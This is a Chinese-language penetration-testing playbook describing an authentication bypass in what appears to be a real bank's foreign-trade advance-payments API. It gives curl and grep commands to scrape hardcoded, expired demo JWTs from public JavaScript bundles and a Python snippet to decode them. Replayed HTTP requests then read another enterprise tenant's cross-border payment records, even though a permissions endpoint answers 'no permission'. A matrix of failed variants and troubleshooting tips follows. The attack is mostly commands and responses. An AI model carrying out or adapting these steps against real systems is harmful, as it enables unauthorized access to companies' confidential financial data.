# COMEX 预付款 BFF：公开过期演示 JWT 切换企业租户 + permissions 结论被无视

目标形态：`https://<OBE_HOST>/obe/modulos/comercio-exterior/comex-pagos-anticipados/api/v1.0/`

## 0. 与既有条目的差异（先看这段，避免重复劳动）

| 条目 | 覆盖内容 |
|---|---|
| kb `obe-comex-pagos-anticipados-bff-no-auth-advance-payments`（id 1070） | 该 BFF **匿名**（零 Authorization）→ 落到服务端默认租户上下文，导出全部 COMEX 操作/SWIFT/单据。其边界结论写作「带/不带 Authorization，业务数据一致」。 |
| kb `obe-module-bff-jwt-exp-not-validated-demo-token`（id 1045） | `/obe/modulos/<module>/` 各 BFF **只验 HS256 签名、不校验 exp** 的通用结论。 |
| **本条** | 把两者合到 COMEX BFF，并**修正 1070 的边界结论**：带上 bundle 内 andrusaba 演示令牌（exp=2024-09-20，已过期）后，同一 `operations` 端点返回的是**另一个企业租户**的数据面（与匿名默认租户不同）；且 `permissions/enterprise` 明确回 `verificado:false` 仍返回业务数据。另附「哪几枚令牌无效、篡改无效」的负面对照。 |

一句话：**匿名 = 默认租户；旧令牌 = 令牌里那个租户；而权限接口说"你没权限"也拦不住数据。**

## 1. 前置条件

1. OBE 企业端公网可达（`/obe/` 路径存在），零账号 / 零 Cookie。
2. 网络必须直连：`curl --noproxy '*'` 或 `python requests.Session().trust_env=False`。
   **挂代理会拿到代理页，造出假 200 / 假 404，是本类目标最常见的误判来源。**
3. 限速 ≥2.5~3s/请求，只做 GET，不要触发写端点。
4. 能匿名下载 `/obe/` 的 JS chunk（用于取演示 JWT）。

## 2. 拿 BFF 基址

```http
GET /obe/modulos/comercio-exterior/assets/settings.json HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 200 application/json
{ "bffBaseUrl": "https://<OBE_HOST>/obe/modulos/comercio-exterior/comex-pagos-anticipados/api/",
  "eComexWeb": "http://<INTERNAL_HOST>:<PORT>" }
```

- `bffBaseUrl` 是真实 API 前缀（SPA assets 与 api 目录名不同，猜路径会 404）；
- `eComexWeb` 回吐内网主机名+端口，可作内网测绘线索。

## 3. 从公开 bundle 取演示 JWT

```bash
BASE='https://<OBE_HOST>'
curl -sS --noproxy '*' "$BASE/obe/" -o obe.html
grep -oE 'src="[^"]+\.js"' obe.html          # 先拿 main.<hash>.js
# 再跟进懒加载 chunk（comercio-exterior / reclamos-ayuda / acuerdo-cuenta-corriente 等）
```

逐层 grep 令牌前缀并去重：

```bash
for js in <chunk 列表>; do
  curl -sS --noproxy '*' "$BASE$js" | grep -oE 'eyJhbGciOiJIUzI1NiJ9\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+'
done | sort -u > tokens.txt
```

解 payload 看身份与 exp（**过期与否不影响利用**，但不同令牌主体在库里存不存在，决定返回 200 还是 500）：

```python
import base64, json
for t in open('tokens.txt').read().split():
    p = t.split('.')[1]
    p += '=' * (-len(p) % 4)
    print(t[:20], json.loads(base64.urlsafe_b64decode(p)))
# 目标：usuario=andrusaba, exp=2024-09-20（已过期）
```

## 4. 三步复现

### 4.1 匿名基线（默认租户）

```http
GET /obe/modulos/comercio-exterior/comex-pagos-anticipados/api/v1.0/operations HTTP/1.1
Host: <OBE_HOST>
state: 2
Accept: application/json

HTTP/1.1 200 OK   ~23.9 KB
[ { "ReferenciaOperacion": "TTE-<BRANCH>-<NUM>-0-1", "Importe": "24,936.00", ... }, ... 52 条 ]
```

`state: 1` → Vigentes，`state: 2` → Históricas。这批数据属于**服务端默认上下文绑定的那个租户**，调用方一个凭据都没带。

### 4.2 带过期演示令牌（切到另一个租户）

```http
GET /obe/modulos/comercio-exterior/comex-pagos-anticipados/api/v1.0/operations HTTP/1.1
Host: <OBE_HOST>
state: 2
Authorization: Bearer <andrusaba 演示 JWT，exp=2024-09-20 已过期>
Accept: application/json

HTTP/1.1 200 OK   ~1.1 KB
# 返回的是另一家企业租户的数据面（cuitEmpresaSeleccionada 与 4.1 不同）
```

**判据**：与 4.1 相比，租户标识 / 记录集合 / 体积明显不同 → 令牌内的身份真的被采纳，且 exp 没有被校验。注意不同演示令牌结果不同：主体在库中存在的返回 200 + 数据，不存在的走 500（见第 5 节）。

### 4.3 权限校验结论被无视（本条最值钱的一点）

```http
GET .../api/v1.0/permissions/enterprise HTTP/1.1
Host: <OBE_HOST>
Authorization: Bearer <同一枚 andrusaba 令牌>

HTTP/1.1 200 OK
{"verificado": false, "mensaje": "USTED NO POSEE PERMISOS PARA REALIZAR ESTA OPERACIÓN - Por favor, contacte al administrador"}
```

拿同一条会话链继续请求 4.2 的 `operations` → **200 + 业务数据照常返回**。

即：服务端明确算出了「无权限」的结论并原样吐给前端，但业务端点并不消费这个结论，鉴权形同虚设（前端本应据此拦页面的逻辑被服务端绕开）。

> 对照：匿名访问同一接口时 `permissions/enterprise` 返回 `verificado:true`（默认上下文自认通过），所以单看这个接口会误以为"有权限"。必须做 4.1 vs 4.2 的租户对照。

## 5. 负面对照矩阵（别在这几条上浪费时间）

| 变异 | 结果 | 解读 |
|---|---|---|
| 无 Authorization | 200 + 默认租户 52 条 | 默认上下文，不是"修好了" |
| andrusaba（exp=2024-09-20，公开） | 200 + 另一租户数据 | **命中** |
| dgutierrez（exp=2023-11-29）打 operations | 500 `NullReferenceException` | 主体在库里查不到，非 401，说明鉴权层放行 |
| test0506（exp=2024-02-20）打 operations | 500 同上 | 同上，别当作"打不动" |
| 改 andrusaba payload、保留原签名 | 500 | 签名层有效，**不能**伪造任意 usuario |
| `alg=none` / 畸形头 | ~9.8 KB SPA / 拦截页 | F5 ASM 层拦下，非应用响应 |
| 随机路径 `.../api/v1.0/zz-rand-<n>` | 404 / 0 B | 排除 catch-all / SPA 回退 |

结论：危害上限 = **能重放的那几枚演示身份各自可见的企业数据**；不可提权到任意 usuario。

## 6. 失败时的常见原因

1. **业务参数写成 query**：`?state=2` 不生效，必须用请求头 `state:`。这是最容易误判"接口已修/无数据"的点。其余头名见 kb 1070 的端点矩阵。
2. **路径猜错**：漏 `api/` 或模块名写成 `comercio-exterior` → 404；先读 `settings.json`。
3. **走代理**：缺 `--noproxy '*'` → 代理页 200/403，正负控全失真。
4. **把 500 NullReferenceException 当成"有鉴权"**：恰恰证明请求穿过了鉴权层。
5. **令牌取错**：bundle 里有多枚演示 JWT，只有主体在库中的那枚（本例 andrusaba）会返回 200；其余 500。
6. **请求过密**：OBE 侧有 WAF/限速，保持 ≥2.5s。

## 7. 影响与边界

- 影响：无需任何有效账号，只用公开 SPA bundle 里硬编码且已过期的签发令牌，即可读取**其他企业租户**的 COMEX 跨境支付操作数据（操作类型、受益人、币种、金额、状态），并与 kb 1070 的匿名路径一起可延伸到 SWIFT pacs.008 / 清算单据 / XLSX 导出。金融与商业机密双重泄露。
- 根因是三条叠加：① 模块 BFF 不校验 JWT exp；② JWT 内身份直接决定租户上下文且无服务端绑定（无会话校验）；③ `permissions/enterprise` 的授权结论不被业务端点消费。
- 边界：全程只读 GET，未对真实客户发起写操作；未取得交易面控制权（见 kb 1070 的 `url-transactional` 阴性结论）；签名层有效，不可伪造任意身份。
- 降级条件：带旧令牌返回 401 / `permissions/enterprise` 与之对应的业务端点开始返回 403 → 已修复。